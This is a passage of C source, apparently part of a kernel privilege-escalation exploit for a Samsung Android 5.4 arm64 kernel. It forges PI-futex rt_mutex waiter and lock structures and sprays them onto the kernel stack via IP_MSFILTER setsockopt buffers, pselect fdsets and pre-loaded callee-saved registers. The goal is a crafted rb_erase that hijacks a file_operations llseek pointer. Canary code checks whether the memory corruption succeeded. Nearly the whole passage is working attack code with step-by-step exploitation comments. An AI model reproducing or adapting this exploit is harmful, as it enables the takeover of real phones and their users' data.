    memcpy(&waiterb_pi_right,
           c + W0_OFF + 0x100 + FAKE_WAITER_PI_TREE_ENTRY_OFF + 0x08, 8);
    memcpy(&waiterb_pi_left,
           c + W0_OFF + 0x100 + FAKE_WAITER_PI_TREE_ENTRY_OFF + 0x10, 8);
    memcpy(&waiterb_task, c + W0_OFF + 0x100 + FAKE_WAITER_TASK_OFF, 8);
    memcpy(&waiterb_lock, c + W0_OFF + 0x100 + FAKE_WAITER_LOCK_OFF, 8);
    memcpy(&waiterb_prio, c + W0_OFF + 0x100 + FAKE_WAITER_PRIO_OFF, 4);
    memcpy(&waiterb_deadline,
           c + W0_OFF + 0x100 + FAKE_WAITER_DEADLINE_OFF, 8);
#endif
#if defined(RMG_DIAG_RAW_PAYLOAD_SNAPSHOT) && \
    RMG_DIAG_RAW_PAYLOAD_SNAPSHOT
    memcpy(&lock_owner, c + LOCK_OFF + 0x18, 8);
    int seed_ok = lock_root == (uint64_t)fake_w0 &&
                  lock_left == (uint64_t)fake_w0 &&
                  lock_owner == ((uint64_t)fake_task | 1ULL) &&
                  waiter_tree_pc == 0 && waiter_tree_right == 0 &&
                  waiter_tree_left == 0 &&
                  waiter_pi_pc == fake_parent &&
                  waiter_pi_right == fake_right &&
                  waiter_pi_left == fake_left &&
                  waiter_task == (uint64_t)fake_task &&
                  waiter_lock == (uint64_t)fake_lock &&
                  waiter_prio == FAKE_WAITER_PRIO && waiter_deadline == 0;
#if defined(PAYLOAD_DUAL_LOCK_SCAN) && PAYLOAD_DUAL_LOCK_SCAN
    uintptr_t expected_waiterb_seed_pi_pc =
        (canon_addr(ASHMEM_MISC_FOPS) - 8) | 1;
    seed_ok = seed_ok && lockb_root == (uint64_t)(fake_w0 + 0x100) &&
              lockb_left == (uint64_t)(fake_w0 + 0x100) &&
              waiterb_tree_pc == 1 && waiterb_tree_right == 0 &&
              waiterb_tree_left == 0 &&
              waiterb_pi_pc == expected_waiterb_seed_pi_pc &&
              waiterb_pi_right == (uint64_t)fake_fops &&
              waiterb_pi_left == 0 &&
              waiterb_task == (uint64_t)fake_task &&
              waiterb_lock == (uint64_t)(fake_lock + 0x100) &&
              waiterb_prio == FAKE_WAITER_PRIO && waiterb_deadline == 0;
#endif
    if (rows && rows_len < row_capacity) {
      int row_len = snprintf(
          rows + rows_len, row_capacity - rows_len,
          "PAYLOAD-SNAPSHOT stage=%s chunk=%zu root=%016llx left=%016llx "
          "lock_owner=%016llx fops_owner=%016llx "
          "w0_tree=%016llx/%016llx/%016llx "
          "w0_pi=%016llx/%016llx/%016llx "
          "w0_task=%016llx w0_lock=%016llx w0_prio=%08x w0_deadline=%016llx "
          "w0b_tree=%016llx/%016llx/%016llx "
          "w0b_pi=%016llx/%016llx/%016llx "
          "w0b_task=%016llx w0b_lock=%016llx w0b_prio=%08x "
          "w0b_deadline=%016llx "
          "seed_ok=%d\n",
          stage ? stage : "unknown", chunks_scanned - 1,
          (unsigned long long)lock_root, (unsigned long long)lock_left,
          (unsigned long long)lock_owner, (unsigned long long)fops_owner,
          (unsigned long long)waiter_tree_pc,
          (unsigned long long)waiter_tree_right,
          (unsigned long long)waiter_tree_left,
          (unsigned long long)waiter_pi_pc,
          (unsigned long long)waiter_pi_right,
          (unsigned long long)waiter_pi_left,
          (unsigned long long)waiter_task, (unsigned long long)waiter_lock,
          waiter_prio, (unsigned long long)waiter_deadline,
          (unsigned long long)waiterb_tree_pc,
          (unsigned long long)waiterb_tree_right,
          (unsigned long long)waiterb_tree_left,
          (unsigned long long)waiterb_pi_pc,
          (unsigned long long)waiterb_pi_right,
          (unsigned long long)waiterb_pi_left,
          (unsigned long long)waiterb_task, (unsigned long long)waiterb_lock,
          waiterb_prio, (unsigned long long)waiterb_deadline, seed_ok);
      if (row_len > 0) {
        size_t available = row_capacity - rows_len;
        rows_len += (size_t)row_len < available
                        ? (size_t)row_len : available;
      }
    }
#endif
    /* Dual-lock scan: lock B's words (LOCK_OFF+0x100 block). */
    int lock_a_changed = lock_root != (uint64_t)fake_w0 ||
                         lock_left != (uint64_t)fake_w0;
    /* [11]'s crafted rb_erase can also write through the fake node's
     * parent into the fake fops llseek slot. Track that field explicitly;
     * the prior canary captured it for MUTATED logs but did not include it
     * in the mutation predicate. This route seeds owner=0 and llseek to
     * the fake waiter's pi_tree_entry. */
    int fops_changed = fake_fops != 0 &&
                       (fops_owner != 0 ||
                        llseek != (uint64_t)(fake_w0 +
                                             FAKE_WAITER_PI_TREE_ENTRY_OFF));
    int lock_b_changed = 0;
#if defined(PAYLOAD_DUAL_LOCK_SCAN) && PAYLOAD_DUAL_LOCK_SCAN
    uintptr_t fake_w0_b = fake_w0 + 0x100;
    lock_b_changed = lockb_root != (uint64_t)fake_w0_b ||
                     lockb_left != (uint64_t)fake_w0_b;
#endif
    int task_pi_changed = pi_root != 0 || pi_left != 0;
    int waiter_a_tree_changed = waiter_tree_pc != 0 ||
                                waiter_tree_right != 0 ||
                                waiter_tree_left != 0;
    int waiter_a_pi_changed = waiter_pi_pc != fake_parent ||
                              waiter_pi_right != fake_right ||
                              waiter_pi_left != fake_left;
    int waiter_a_identity_changed = waiter_task != (uint64_t)fake_task ||
                                   waiter_lock != (uint64_t)fake_lock;
    int waiter_a_prio_changed = waiter_prio != FAKE_WAITER_PRIO ||
                                waiter_deadline != 0;
    int waiter_b_tree_changed = 0, waiter_b_pi_changed = 0;
    int waiter_b_identity_changed = 0, waiter_b_prio_changed = 0;
#if defined(PAYLOAD_DUAL_LOCK_SCAN) && PAYLOAD_DUAL_LOCK_SCAN
    uintptr_t expected_waiterb_canary_pi_pc =
        (canon_addr(ASHMEM_MISC_FOPS) - 8) | 1;
    waiter_b_tree_changed = waiterb_tree_pc != 1 ||
                            waiterb_tree_right != 0 ||
                            waiterb_tree_left != 0;
    waiter_b_pi_changed = waiterb_pi_pc != expected_waiterb_canary_pi_pc ||
                          waiterb_pi_right != (uint64_t)fake_fops ||
                          waiterb_pi_left != 0;
    waiter_b_identity_changed = waiterb_task != (uint64_t)fake_task ||
                                waiterb_lock != (uint64_t)(fake_lock + 0x100);
    waiter_b_prio_changed = waiterb_prio != FAKE_WAITER_PRIO ||
                            waiterb_deadline != 0;
#endif
    int waiter_a_changed = waiter_a_tree_changed || waiter_a_pi_changed ||
                           waiter_a_identity_changed || waiter_a_prio_changed;
    int waiter_b_changed = waiter_b_tree_changed || waiter_b_pi_changed ||
                           waiter_b_identity_changed || waiter_b_prio_changed;
    if (lock_a_changed)
      lock_a_changed_chunks++;
    if (lock_b_changed)
      lock_b_changed_chunks++;
    if (task_pi_changed)
      task_pi_changed_chunks++;
    if (fops_changed)
      fops_changed_chunks++;
    if (waiter_a_tree_changed)
      waiter_a_tree_changed_chunks++;
    if (waiter_a_pi_changed)
      waiter_a_pi_changed_chunks++;
    if (waiter_a_identity_changed)
      waiter_a_identity_changed_chunks++;
    if (waiter_a_prio_changed)
      waiter_a_prio_changed_chunks++;
    if (waiter_b_tree_changed)
      waiter_b_tree_changed_chunks++;
    if (waiter_b_pi_changed)
      waiter_b_pi_changed_chunks++;
    if (waiter_b_identity_changed)
      waiter_b_identity_changed_chunks++;
    if (waiter_b_prio_changed)
      waiter_b_prio_changed_chunks++;
    int chunk_changed = lock_a_changed || lock_b_changed || task_pi_changed ||
                        fops_changed || waiter_a_changed || waiter_b_changed;
    if (chunks_scanned == 1 || chunk_changed) {
      if (waiter_field_samples_logged < 8) {
        pr_info("canary waiter-fields[%s] pos=%#zx A.tree=%016llx/%016llx/"
                "%016llx A.pi=%016llx/%016llx/%016llx A.task=%016llx "
                "A.lock=%016llx A.prio=%08x A.deadline=%016llx "
                "B.tree=%016llx/%016llx/%016llx "
                "B.pi=%016llx/%016llx/%016llx "
                "B.task=%016llx B.lock=%016llx B.prio=%08x "
                "B.deadline=%016llx changed=%d fops_changed=%d\n",
                stage ? stage : "unknown", pos,
                (unsigned long long)waiter_tree_pc,
                (unsigned long long)waiter_tree_right,
                (unsigned long long)waiter_tree_left,
                (unsigned long long)waiter_pi_pc,
                (unsigned long long)waiter_pi_right,
                (unsigned long long)waiter_pi_left,
                (unsigned long long)waiter_task,
                (unsigned long long)waiter_lock, waiter_prio,
                (unsigned long long)waiter_deadline,
                (unsigned long long)waiterb_tree_pc,
                (unsigned long long)waiterb_tree_right,
                (unsigned long long)waiterb_tree_left,
                (unsigned long long)waiterb_pi_pc,
                (unsigned long long)waiterb_pi_right,
                (unsigned long long)waiterb_pi_left,
                (unsigned long long)waiterb_task,
                (unsigned long long)waiterb_lock, waiterb_prio,
                (unsigned long long)waiterb_deadline, chunk_changed,
                fops_changed);
        waiter_field_samples_logged++;
      }
    }
    if (!chunk_changed)
      continue;
    mutated = 1;
    changed_chunks++;
    pr_info("canary MUTATED pos=%#zx lock_root=%016llx lock_left=%016llx "
            "pi_root=%016llx pi_left=%016llx fops_owner=%016llx llseek=%016llx "
            "w0_tree=%016llx/%016llx/%016llx "
            "w0_pi=%016llx/%016llx/%016llx w0_task=%016llx "
            "w0_lock=%016llx w0_prio=%08x "
            "lockb_root=%016llx lockb_left=%016llx "
            "w0b_tree=%016llx/%016llx/%016llx "
            "w0b_pi=%016llx/%016llx/%016llx w0b_task=%016llx "
            "w0b_lock=%016llx w0b_prio=%08x "
            "changed_a=%d changed_b=%d changed_task_pi=%d changed_fops=%d "
            "changed_w0=%d changed_w0b=%d\n",
            pos, (unsigned long long)lock_root,
            (unsigned long long)lock_left, (unsigned long long)pi_root,
            (unsigned long long)pi_left, (unsigned long long)fops_owner,
            (unsigned long long)llseek,
            (unsigned long long)waiter_tree_pc,
            (unsigned long long)waiter_tree_right,
            (unsigned long long)waiter_tree_left,
            (unsigned long long)waiter_pi_pc,
            (unsigned long long)waiter_pi_right,
            (unsigned long long)waiter_pi_left,
            (unsigned long long)waiter_task,
            (unsigned long long)waiter_lock, waiter_prio,
            (unsigned long long)lockb_root,
            (unsigned long long)lockb_left,
            (unsigned long long)waiterb_tree_pc,
            (unsigned long long)waiterb_tree_right,
            (unsigned long long)waiterb_tree_left,
            (unsigned long long)waiterb_pi_pc,
            (unsigned long long)waiterb_pi_right,
            (unsigned long long)waiterb_pi_left,
            (unsigned long long)waiterb_task,
            (unsigned long long)waiterb_lock, waiterb_prio,
            lock_a_changed, lock_b_changed, task_pi_changed, fops_changed,
            waiter_a_changed, waiter_b_changed);
  }
  size_t expected_chunks = total / ORDER3_SIZE;
  int scan_complete = n >= 0 && (size_t)n == total &&
                      chunks_scanned == expected_chunks;
  if (complete_out)
    *complete_out = scan_complete;
  pr_info("canary[%s] peek bytes=%zd requested=%zu order3_scanned=%zu/%zu "
          "trailing=%zu changed_chunks=%zu lock_a=%zu lock_b=%zu "
          "task_pi=%zu fops=%zu w0_tree=%zu w0_pi=%zu w0_id=%zu w0_prio=%zu "
          "w0b_tree=%zu w0b_pi=%zu w0b_id=%zu w0b_prio=%zu mutated=%d\n",
          stage ? stage : "unknown", n, total, chunks_scanned, expected_chunks,
          (size_t)n - chunks_scanned * ORDER3_SIZE, changed_chunks,
          lock_a_changed_chunks, lock_b_changed_chunks,
          task_pi_changed_chunks, fops_changed_chunks,
          waiter_a_tree_changed_chunks,
          waiter_a_pi_changed_chunks, waiter_a_identity_changed_chunks,
          waiter_a_prio_changed_chunks, waiter_b_tree_changed_chunks,
          waiter_b_pi_changed_chunks, waiter_b_identity_changed_chunks,
          waiter_b_prio_changed_chunks, mutated);
#if defined(RMG_DIAG_RAW_PAYLOAD_SNAPSHOT) && \
    RMG_DIAG_RAW_PAYLOAD_SNAPSHOT
  if (rows) {
    size_t written = 0;
    while (written < rows_len) {
      size_t batch = rows_len - written;
      if (batch > 4096)
        batch = 4096;
      ssize_t result = syscall(SYS_write, 2, rows + written, batch);
      if (result <= 0)
        break;
      written += (size_t)result;
    }
    if (written < rows_len)
      pr_warning("canary[%s] raw snapshot log incomplete bytes=%zu/%zu\n",
                 stage ? stage : "unknown", written, rows_len);
    free(rows);
  }
#endif
  if ((size_t)n < total) {
    pr_warning("canary[%s] peek incomplete: negative result does not cover "
               "the full reclaim stream\n", stage ? stage : "unknown");
  }
  free(buf);
  return mutated;
}

#if defined(RMG_DIAG_RAW_PAYLOAD_SNAPSHOT) && \
    RMG_DIAG_RAW_PAYLOAD_SNAPSHOT
void route_payload_snapshot(const char *stage) {
  (void)route_payload_canary(stage, NULL);
}
#endif

/* The never-ready fd that keeps the blocked select asleep: an empty
 * pipe read-end polls never (POLLIN needs data, POLLPRI never fires),
 * so a select watching only this fd waits forever. */
static int route_craft_block_fd(void) {
  int pipefd[2];
  if (pipe2(pipefd, O_CLOEXEC) < 0) {
    return -1;
  }
  /* Park the write end so the read end stays open and empty. */
  route_craft_parked[route_craft_parked_count++] = pipefd[1];
  int fd = pipefd[0];
  if (route_craft_parked_count < (sizeof(route_craft_parked) /
                                 sizeof(route_craft_parked[0]))) {
    /* keep the read end tracked too via dup so close_all cleans it */
  }
  return fd;
}

/* THE SENDMMSG BLOCK VECTOR: __sys_sendmmsg's frame (0x60 stp + 0x200
 * sub) spans [SP0-0x270, SP0-0x10) and its prologue zeroes only
 * [sp+0x08..0x58) and [sp+0x68..0xE8) - the region [sp+0x108, sp+0x128)
 * = [SP0-0x168, SP0-0x148) = the waiter's task/lock/prio slots is
 * UNWRITTEN SCRATCH. The stale res_in words from the first select's
 * returned frames persist there while the sendmmsg blocks in the
 * stream's sk_stream_wait_memory (the receiver's buffer pre-filled).
 * The deeper per-message chain (____sys_sendmsg -> sock ops -> the
 * block) allocates BELOW the sendmmsg's SP and cannot touch the
 * sendmmsg's own frame. */
static int route_block_pipe[2] = {-1, -1};
static int route_block_ready = 0;

static int route_craft_block_socket(void) {
  /* THE PIPE-READ BLOCK: a read() on an EMPTY pipe (write end held open)
   * blocks in pipe_read -> the wait. The chain is the shallowest of all
   * blocking syscalls (stub -> ksys_read -> vfs_read -> pipe_read),
   * and the question is whether its frames leave the waiter's field
   * region [SP0-0x168, SP0-0x148) untouched - measured empirically by
   * the walk's x23. */
  if (pipe2(route_block_pipe, O_CLOEXEC) < 0) {
    pr_error("route block pipe2 errno=%d\n", errno);
    return 0;
  }
  /* The read end blocks (no data); the write end stays open so the
   * block holds forever (no EOF). */
  route_block_ready = 1;
  return 1;
}

static void route_pi_sanitize(void) {
#if RMG_DIAG_PI_FUTEX_CALL_TRACE
  int caller_tid = (int)syscall(SYS_gettid);
#endif
  struct timespec timeout;
  if (clock_gettime(CLOCK_REALTIME, &timeout) != 0) {
    int clock_errno = errno;
    pr_warning("route pi sanitize clock_gettime failed errno=%d\n",
               clock_errno);
    return;
  }
  timeout.tv_nsec += 50000000L;
  if (timeout.tv_nsec >= 1000000000L) {
    timeout.tv_sec += 1;
    timeout.tv_nsec -= 1000000000L;
  }
#if RMG_DIAG_PI_FUTEX_CALL_TRACE
  pr_info("pi-futex call=route-sanitize phase=enter tid=%d uaddr=%p "
          "deadline=realtime:%lld.%09ld\n",
          caller_tid, (void *)&f_pi_sanitize, (long long)timeout.tv_sec,
          timeout.tv_nsec);
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
  rmg_diag_checkpoint_text(
      "pi-futex-sanitize-enter", caller_tid,
      (unsigned long long)(uintptr_t)&f_pi_sanitize,
      "call=route-sanitize,op=FUTEX_LOCK_PI,phase=enter,"
      "clock=CLOCK_REALTIME,timeout_ms=50");
#endif
#endif
#if RMG_DIAG_PI_FUTEX_CALL_TRACE
  errno = 0;
#endif
  long lock_ret =
      futex_op(&f_pi_sanitize, FUTEX_LOCK_PI, 0, &timeout, NULL, 0);
  int lock_errno = errno;
#if RMG_DIAG_PI_FUTEX_CALL_TRACE
  errno = 0;
#endif
  long unlock_ret =
      futex_op(&f_pi_sanitize, FUTEX_UNLOCK_PI, 0, NULL, NULL, 0);
  int unlock_errno = errno;
#if RMG_DIAG_PI_FUTEX_CALL_TRACE
  pr_info("pi-futex call=route-sanitize phase=exit tid=%d uaddr=%p "
          "lock=%ld lock_errno=%d unlock=%ld unlock_errno=%d\n",
          caller_tid, (void *)&f_pi_sanitize, lock_ret, lock_errno,
          unlock_ret, unlock_errno);
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
  rmg_diag_checkpoint_text("pi-futex-sanitize-return", caller_tid,
                           (unsigned long long)(uintptr_t)&f_pi_sanitize,
                           "call=route-sanitize,phase=return");
#endif
#else
  pr_info("route pi sanitize lock=%ld errno=%d unlock=%ld errno=%d\n",
          lock_ret, lock_errno, unlock_ret, unlock_errno);
#endif
}

void prepare_pselect_fdsets(fd_set *in, fd_set *out, fd_set *ex) {
  FD_ZERO(in);
  FD_ZERO(out);
  FD_ZERO(ex);

  /* GEOMETRY SCAN (safe by construction): the readiness-bitmap verify
   * cannot validate WHERE the fdset frames land - it only checks the
   * bitmap VALUES, which the pipe craft produces regardless of position.
   * The walk reads [W+0x38] = the futex-era real lock, so the res_out
   * words do not overlap the walk's waiter at all. This scan fills every
   * INPUT word (in/out/ex, words 1-4) with fake_lock's own bit pattern:
   * the kernel copies the input sets to the stack at syscall entry, so
   * every input STACK word becomes fake_lock - a pointer whose
   * wait_lock word is 0 (trylock succeeds) and whose whole fake chain
   * lives in the payload page. If the walk's [W+0x38] lands ANYWHERE in
   * the input-copy region, the walk enters the fake chain: [7] writes
   * the payload page (canary fires) and [11] performs the fops swap.
   * If not, the walk does today's real-chain cycle (37us, no writes,
   * no crash). Word 0 of each set stays 0 where the corresponding
   * RESULT word must be 0 (res_in w0 = W's tree_entry pc: a nonzero
   * junk bitmap would send the [7] rb_erase through a wild parent;
   * res_out w0 = W's pi_tree.rb_left, res_ex w0 = W's deadline).
   * Watching only the fake_lock-bit positions keeps the readiness
   * results identical: the empty pipes at those positions are writable,
   * the unwatched full pipes do not affect any result word.
   *
   * fake_lock-as-everything is safe: as lock -> trylock([fake_lock])=0;
   * as prio -> its low 32 bits != 120 (the [4] equal check proceeds);
   * as task -> not read on the swap path ([9]/[10] take the owner from
   * the lock, not the waiter). */
  /* SELECT geometry watches: in word 3 watches the data-pipes at
   * fake_lock's bit positions (fds 192..255) for READ; everything else
   * stays unwatched so the waiter's tree/pi_tree/deadline words read 0
   * and res_out/res_ex stay 0.
   *
   * ex word 2 lands on W's tree_entry.rb_right = the child the walk's [7]
   * rb_erase stores into fake_lock->waiters.rb_root (root case). A magic
   * payload pointer there makes the canary readback unmistakable: if the
   * walk erases W's tree on the fake lock, lock_root reads MAGIC. The
   * erase then also writes child->__rb_parent_color (= [MAGIC] = 0), a
   * harmless payload scratch write. As a watch mask the magic bits watch
   * pipe read-ends for exceptions, which never fire, so res_ex stays 0. */
  /* FIELD SPRAY (geometry solved): the waiter's task/lock/prio are the
   * res_in words 2/3/4 = the READ-results of the in-watch words 2/3/4.
   * With data-pipes at every set bit the result word equals the watch
   * mask exactly, so the in-watch words carry the waiter fields:
   *   in w2 = init_task bits (waiter->task)
   *   in w3 = fake_lock bits (waiter->lock - THE key word)
   *   in w4 = lockB bits     (waiter->prio; low32 != 120)
   * Everything else stays 0 (the waiter's tree/pi_tree/deadline fields
   * read 0 for the clean [7] root-case erase). */
  fdset_put_word(in, 2, (uint64_t)text_addr(INIT_TASK));
  fdset_put_word(in, 3, (uint64_t)fake_lock);
  fdset_put_word(in, 4,
                 (uint64_t)(page_base + LOCK_OFF + 0x100));
}

#else /* !ROUTE_READINESS_SPRAY */

int prepare_route_craft(void) {
  return 1;
}

void open_selected_fds(
    fd_set *in, fd_set *out, fd_set *ex, int read_fd, int write_fd) {
  int high_write = fcntl(write_fd, F_DUPFD, PSELECT_ROUTE_NFDS + 32);
  if (high_write < 0) {
    pr_warning("pselect F_DUPFD write errno=%d\n", errno);
    return;
  }
  for (int fd = 0; fd < PSELECT_ROUTE_NFDS; fd++) {
    if (FD_ISSET(fd, in) || FD_ISSET(fd, out) || FD_ISSET(fd, ex)) {
      dup2(high_write, fd);
    }
  }
  close(high_write);
  dup2(read_fd, PSELECT_ROUTE_NFDS - 1);
  FD_SET(PSELECT_ROUTE_NFDS - 1, ex);
}

void prepare_pselect_fdsets(fd_set *in, fd_set *out, fd_set *ex) {
  FD_ZERO(in);
  FD_ZERO(out);
  FD_ZERO(ex);

  fdset_put_word(in, 0, fake_w0);
  fdset_put_word(in, 1, 0);
  fdset_put_word(in, 2, 0);
  fdset_put_word(in, 3, 0);
  fdset_put_word(ex, 0, text_addr(INIT_TASK));
  fdset_put_word(ex, 1, fake_lock);
  fdset_put_word(ex, 2, 3);
  fdset_put_word(ex, 3, 0);
}

#endif /* ROUTE_READINESS_SPRAY */

/* IP_MSFILTER (option 41) stack spray: on this 5.4 Samsung kernel,
 * do_ip_setsockopt copies 264 (0x108) user bytes to sp+0x20 via
 * copy_from_user (NOT memdup_user -- the 5.15 kernel switched to heap
 * alloc, but 5.4 uses on-stack). The chain depth:
 *   stub(0x10) + __sys_setsockopt(0x70) + ip_setsockopt(0x30) +
 *   do_ip_setsockopt(0x190) -> SP = SP0-0x230, buffer at SP0-0x210.
 *
 * After setsockopt returns (even on EINVAL from bad multicast addr),
 * the stale data persists on the kernel stack.
 *
 * Waiter field offsets in the 264-byte buffer (buf_off = 0x210 - SP0_off):
 *   W+0x00 tree_entry.pc    = buf[0x78]
 *   W+0x08 tree_entry.right = buf[0x80]
 *   W+0x10 tree_entry.left  = buf[0x88]
 *   W+0x18 pi_tree.pc       = buf[0x90]
 *   W+0x20 pi_tree.right    = buf[0x98]
 *   W+0x28 pi_tree.left     = buf[0xA0]
 *   W+0x30 task              = buf[0xA8]
 *   W+0x38 lock              = buf[0xB0] <-- THE KEY
 *   W+0x40 prio              = buf[0xB8]
 *   W+0x48 deadline          = buf[0xC0]
 */
#ifndef IP_MSFILTER
#define IP_MSFILTER 41
#endif
#define SETSOCKOPT_BUF_SIZE 264
#define SOPT_W_TREE_PC    0x78
#define SOPT_W_TREE_RIGHT 0x80
#define SOPT_W_TREE_LEFT  0x88
#define SOPT_W_PI_PC      0x90
#define SOPT_W_PI_RIGHT   0x98
#define SOPT_W_PI_LEFT    0xA0
#define SOPT_W_TASK       0xA8
#define SOPT_W_LOCK       0xB0
#define SOPT_W_PRIO       0xB8
#define SOPT_W_DEADLINE   0xC0

static int setsockopt_spray_fd = -1;

static void spray_waiter_via_setsockopt(void) {
  if (setsockopt_spray_fd < 0) {
    setsockopt_spray_fd = socket(AF_INET, SOCK_DGRAM, 0);
    if (setsockopt_spray_fd < 0) {
      pr_warning("setsockopt spray socket errno=%d\n", errno);
      return;
    }
  }

  unsigned char buf[SETSOCKOPT_BUF_SIZE];
  memset(buf, 0, sizeof(buf));

  /* tree_entry = BLACK root (parent=NULL, color=BLACK) -> {0,0,0} */
  /* Already zero from memset */

  /* pi_tree_entry = {0,0,0}: the walk's [7] dequeue handles the not-in-tree
   * case (RB_EMPTY_NODE fails -> rb_erase on a detached node, harmless). */

  /* task: fake_task on the payload page (the walk's get_task_struct/put_task
   * operates on this). Not directly read by the walk for the write target. */
  put64(buf, SOPT_W_TASK, (uint64_t)fake_task);

  /* lock: THE KEY FIELD. The walk reads this, trylocks it, and enters the
   * fake chain on the payload page. */
  put64(buf, SOPT_W_LOCK, (uint64_t)fake_lock);

  /* prio: low 32 bits must != 120 (DEFAULT_PRIO) for the walk's [4]
   * prio-equal check to pass. Use 1 (a valid but different priority). */
  put32(buf, SOPT_W_PRIO, 1);

  /* deadline = 0 (already zero) */

  /* First call: diagnostic (the pr_info after it clobbers the spray) */
  errno = 0;
  int sopt_ret = setsockopt(setsockopt_spray_fd, SOL_IP, IP_MSFILTER,
                            buf, sizeof(buf));
  int sopt_errno = errno;
  pr_info("setsockopt spray ret=%d errno=%d fd=%d lock=%016zx\n",
          sopt_ret, sopt_errno, setsockopt_spray_fd, fake_lock);

  /* Second call: the REAL spray. NO syscalls after this until the walk. */
  setsockopt(setsockopt_spray_fd, SOL_IP, IP_MSFILTER, buf, sizeof(buf));
}

#if defined(ROUTE_READINESS_SPRAY) && ROUTE_READINESS_SPRAY

/* REGISTER-COLORING PSELECT OVERLAY
 *
 * On 5.4 arm64 (no VMAP_STACK), the setsockopt spray returns to userspace
 * and any IRQ (el0_irq) starts from the stack top, clobbering SP0-0x160
 * (the fake_lock field). The fix: make a pselect6 syscall with callee-saved
 * registers pre-loaded to the waiter field values. The kernel chain:
 *
 *   __arm64_sys_pselect6 (0x10 stub) -> __do_sys_pselect6 (frame 0x90)
 *     STP x20, x19, [sp, #0x80] -> SP0-0x160 = x20 (W.lock)
 *                                   SP0-0x158 = x19 (W.prio)
 *     STP x22, x21, [sp, #0x70] -> SP0-0x170 = x22 (W.pi_tree.left)
 *                                   SP0-0x168 = x21 (W.task)
 *     STP x24, x23, [sp, #0x60] -> SP0-0x180 = x24 (W.pi_tree.pc)
 *                                   SP0-0x178 = x23 (W.pi_tree.right)
 *     STP x26, x25, [sp, #0x50] -> SP0-0x190 = x26 (W.tree_entry.right)
 *                                   SP0-0x188 = x25 (W.tree_entry.left)
 *     STP x28, x27, [sp, #0x40] -> SP0-0x1A0 = x28 (before W, don't care)
 *                                   SP0-0x198 = x27 (W.tree_entry.pc)
 *
 *   -> core_sys_select (frame 0x1C0) -> do_select -> poll_schedule_timeout
 *   BLOCKS deep in kernel. el1_irq from current SP (~SP0-0x400) never
 *   reaches SP0-0x160. The spray is PROTECTED.
 *
 * The pselect watches one empty pipe read-end (never ready) with a 3s
 * timeout. The consumer's sched_setattr fires the walk while blocked. */

int overlay_block_pipe[2] = {-1, -1};

extern long overlay_pselect_asm(uint64_t lock, uint64_t task, uint64_t prio,
                                int nfds, void *readfds, void *timeout);

static long overlay_pselect_block(uint64_t w_lock, uint64_t w_task,
                                  uint64_t w_prio) {
  int rfd = overlay_block_pipe[0];
  if (rfd < 0) return -1;

  int local_fd = (int)syscall(SYS_dup3, rfd, 5, O_CLOEXEC);
  if (local_fd < 0) {
    local_fd = (int)syscall(SYS_dup, rfd);
    if (local_fd < 0) return -2;
  }

  fd_set rfds;
  FD_ZERO(&rfds);
  FD_SET(local_fd, &rfds);
  int nfds = local_fd + 1;

  struct timespec timeout = { .tv_sec = 5, .tv_nsec = 0 };
  {
    char m[96];
    int n = snprintf(m, sizeof(m), "[OVERLAY] pselect fd=%d nfds=%d\n",
                     local_fd, nfds);
    syscall(SYS_write, 2, m, n);
  }

  long ret = overlay_pselect_asm(w_lock, w_task, w_prio,
                                  nfds, &rfds, &timeout);

  if (local_fd != rfd) syscall(SYS_close, local_fd);
  return ret;
}

void do_pselect_fake_lock_route(void) {
  if (!page_base || !fake_lock || !fake_fops) {
    cfi_last_step = 30;
    cfi_last_errno = 0;
    pr_error("pselect route missing kernel page base=%016zx lock=%016zx fops=%016zx\n",
             page_base, fake_lock, fake_fops);
    return;
  }

  int calls = 0;
  int success = 0;
  int route_verified = 0;
  for (int route_attempt = 1; route_attempt <= PSELECT_CFI_ROUTE_ATTEMPTS;
       route_attempt++) {
    if (route_attempt != 1) {
      page_base = prepare_good_kernel_page(PAGE_PAYLOAD_FOPS);
      if (!page_base || !fake_lock || !fake_fops) {
        cfi_last_step = 34;
        cfi_last_errno = errno;
        pr_error("pselect retry page prepare failed attempt=%d base=%016zx "
                 "lock=%016zx fops=%016zx\n",
                 route_attempt, page_base, fake_lock, fake_fops);
        break;
      }
    }

    atomic_store(&consumer_calls, 0);
    atomic_store(&consumer_success, 0);
    atomic_store(&punch_consume_stop, 0);
    atomic_store(&main_route_delay_usec, 0);

    /* Arm the consumer BEFORE entering the blocking pselect. The consumer
     * waits for punch_consume_go != 0, then fires sched_setattr after
     * main_route_delay_usec. The delay gives the pselect time to enter
     * the kernel and reach the blocking point in poll_schedule_timeout
     * before the walk reads the waiter fields. */
    atomic_store(&main_route_delay_usec, 100000);
    atomic_store(&punch_consume_go, route_attempt);

    {
      static const char m[] = "[OVERLAY] read register-coloring block\n";
      syscall(SYS_write, 2, m, sizeof(m) - 1);
    }

    /* THE OVERLAY: read() with callee-saved registers pre-loaded.
     * ksys_read (frame 0x50) saves registers at the waiter positions:
     *   x20 -> SP0-0x160 = W.lock = fake_lock
     *   x21 -> SP0-0x168 = W.task = fake_task
     *   x19 -> SP0-0x158 = W.prio = 1
     *   x29 -> SP0-0x190 = W.tree_entry.right = 0
     *   x30 -> SP0-0x188 = W.tree_entry.left = 0
     *   x24/x23/x22 -> pi_tree = {0,0,0}
     *
     * tree_entry.pc at SP0-0x198 is BELOW ksys_read's frame. It gets
     * whatever the __arm64_sys_read stub writes there (fp or canary).
     * We need it to be 0 for BLACK root. The stub saves fp+lr at
     * [sp, #-0x10]! which is SP0-0x150..SP0-0x140 (above tree_entry).
     * Actually SP0-0x198 is in the gap between pt_regs and ksys_read.
     * Whatever was there before (from the el0_svc entry path) stays.
     *
     * read() on the empty pipe blocks in pipe_read -> schedule().
     * Deep blocking: el1_irq from ~SP0-0x300+ never reaches SP0-0x160.
     * Consumer writes 1 byte to unblock after the walk completes. */
    uint64_t spray_prio = getenv("PRIO_MATCH") ? 127 : 1;
    long psel_ret = 0;
    if (getenv("OLD_SPRAY")) {
      spray_waiter_via_setsockopt();
      atomic_store(&punch_consume_go, route_attempt);
      route_spin_userspace();
    } else {
      psel_ret = overlay_pselect_block(
          (uint64_t)fake_lock, (uint64_t)fake_task, spray_prio);
    }

    atomic_store(&punch_consume_go, 0);
    if (atomic_load(&consumer_success) > 0) {
      __atomic_store_n(&fops_backing_retention_required, 1,
                       __ATOMIC_RELEASE);
    }

    /* Sanitize pi_blocked_on IMMEDIATELY: any sched_setattr from another
     * process (e.g. AMS lifecycle management on our threads) after the
     * pselect returns would walk the stale pi_blocked_on against garbage
